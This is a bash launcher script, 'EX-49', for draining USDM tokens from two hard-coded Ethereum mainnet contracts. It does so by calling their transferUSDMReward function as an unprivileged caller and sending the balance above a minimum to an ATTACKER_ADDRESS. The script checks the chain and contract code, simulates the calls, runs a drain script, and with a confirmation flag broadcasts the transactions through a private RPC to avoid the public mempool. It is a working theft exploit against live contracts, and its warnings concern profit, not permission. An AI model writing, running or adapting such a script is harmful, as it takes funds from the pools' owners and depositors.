#!/usr/bin/env bash
# EX-49 guarded launcher: preflight + dry-run default + chain-id check + confirm gate.
# NO-GO economics: do not broadcast unless you explicitly accept dust profit.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

RP0="0xe777FF5F62a552F41200c1b61B8811cE7d64Bfc5"
RP1="0xf132F417CE26e2192B6B6295E6c88395e8bF81Af"
USDM="0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C"
EXPECTED_CODEHASH="0x0d9b2fa2ed679b6a3d4b41c52d9fb500aec8ae29499737b526f7c24ae8216fdb"

: "${RPC_URL:?set RPC_URL to a full Ethereum mainnet RPC (read/preflight endpoint)}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-REDACTED}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "1" ]]; then
  echo "ABORT: RPC_URL chain id=$chain_id, expected 1 (Ethereum mainnet)" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")

# Codehash integrity check (contracts are immutable; no proxy upgrade path)
codehash0=$(cast keccak "$(cast code "$RP0" --rpc-url "$RPC_URL")")
codehash1=$(cast keccak "$(cast code "$RP1" --rpc-url "$RPC_URL")")
if [[ "$codehash0" != "$EXPECTED_CODEHASH" || "$codehash1" != "$EXPECTED_CODEHASH" ]]; then
  echo "ABORT: codehash changed (RP0=$codehash0 RP1=$codehash1 expected=$EXPECTED_CODEHASH)" >&2
  exit 1
fi

bal0=$(cast call "$USDM" "balanceOf(address)(uint256)" "$RP0" --rpc-url "$RPC_URL" | awk '{print $1}')
min0=$(cast call "$RP0" "MIN_LP_CAPITAL()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
bal1=$(cast call "$USDM" "balanceOf(address)(uint256)" "$RP1" --rpc-url "$RPC_URL" | awk '{print $1}')
min1=$(cast call "$RP1" "MIN_LP_CAPITAL()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
amt0=$(( bal0 > min0 ? bal0 - min0 : 0 ))
amt1=$(( bal1 > min1 ? bal1 - min1 : 0 ))

if (( amt0 <= 0 && amt1 <= 0 )); then
  echo "ABORT: both pools have no USDM above MIN_LP_CAPITAL (already drained)" >&2
  exit 1
fi

if [[ -z "${ATTACKER_ADDRESS:-}" ]]; then
  if [[ "$MODE" == "--broadcast" ]]; then
    : "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
    ATTACKER_ADDRESS=$(cast wallet address --private-key "$PRIVATE_KEY")
  else
    echo "ABORT: set ATTACKER_ADDRESS (recipient) for dry-run" >&2
    exit 1
  fi
fi

echo "EX-49 preflight"
echo "  chain_id=1 block=$block"
echo "  RP0=$RP0 balance_wei=$bal0 min_wei=$min0 drain_wei=$amt0"
echo "  RP1=$RP1 balance_wei=$bal1 min_wei=$min1 drain_wei=$amt1"
echo "  recipient=$ATTACKER_ADDRESS"
echo "  total_drain_wei=$((amt0 + amt1))"
echo "  WARNING: verdict is NO-GO; full-exit net at pinned gas is ~\$0.031-0.034 (<\$5)."

# Read-only eth_call simulation of the exact calls
if (( amt0 > 0 )); then
  cast call "$RP0" "transferUSDMReward(address,uint256)" "$ATTACKER_ADDRESS" "$amt0" \
    --from "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL" >/dev/null
fi
if (( amt1 > 0 )); then
  cast call "$RP1" "transferUSDMReward(address,uint256)" "$ATTACKER_ADDRESS" "$amt1" \
    --from "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL" >/dev/null
fi
echo "  eth_call simulation: OK (both calls would succeed from unprivileged caller)"

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast). Running forge script simulation..."
  DRY_RUN=1 ATTACKER_ADDRESS="$ATTACKER_ADDRESS" forge script script/EX49Drain.s.sol:EX49Drain \
    --rpc-url "$RPC_URL" -vvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

# Broadcast mode gates
: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2
  exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "1" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 1" >&2
  exit 1
fi
echo "  broadcast_rpc=$BROADCAST_RPC_URL (default Flashbots Protect; set BROADCAST_RPC_URL=https://rpc.mevblocker.io to alternate)"
echo "  CONFIRM_BROADCAST accepted; broadcasting 2 sequential txs..."
DRY_RUN=0 forge script script/EX49Drain.s.sol:EX49Drain \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvv
echo "BROADCAST complete. Verify on https://etherscan.io/address/$RP0 and $RP1"
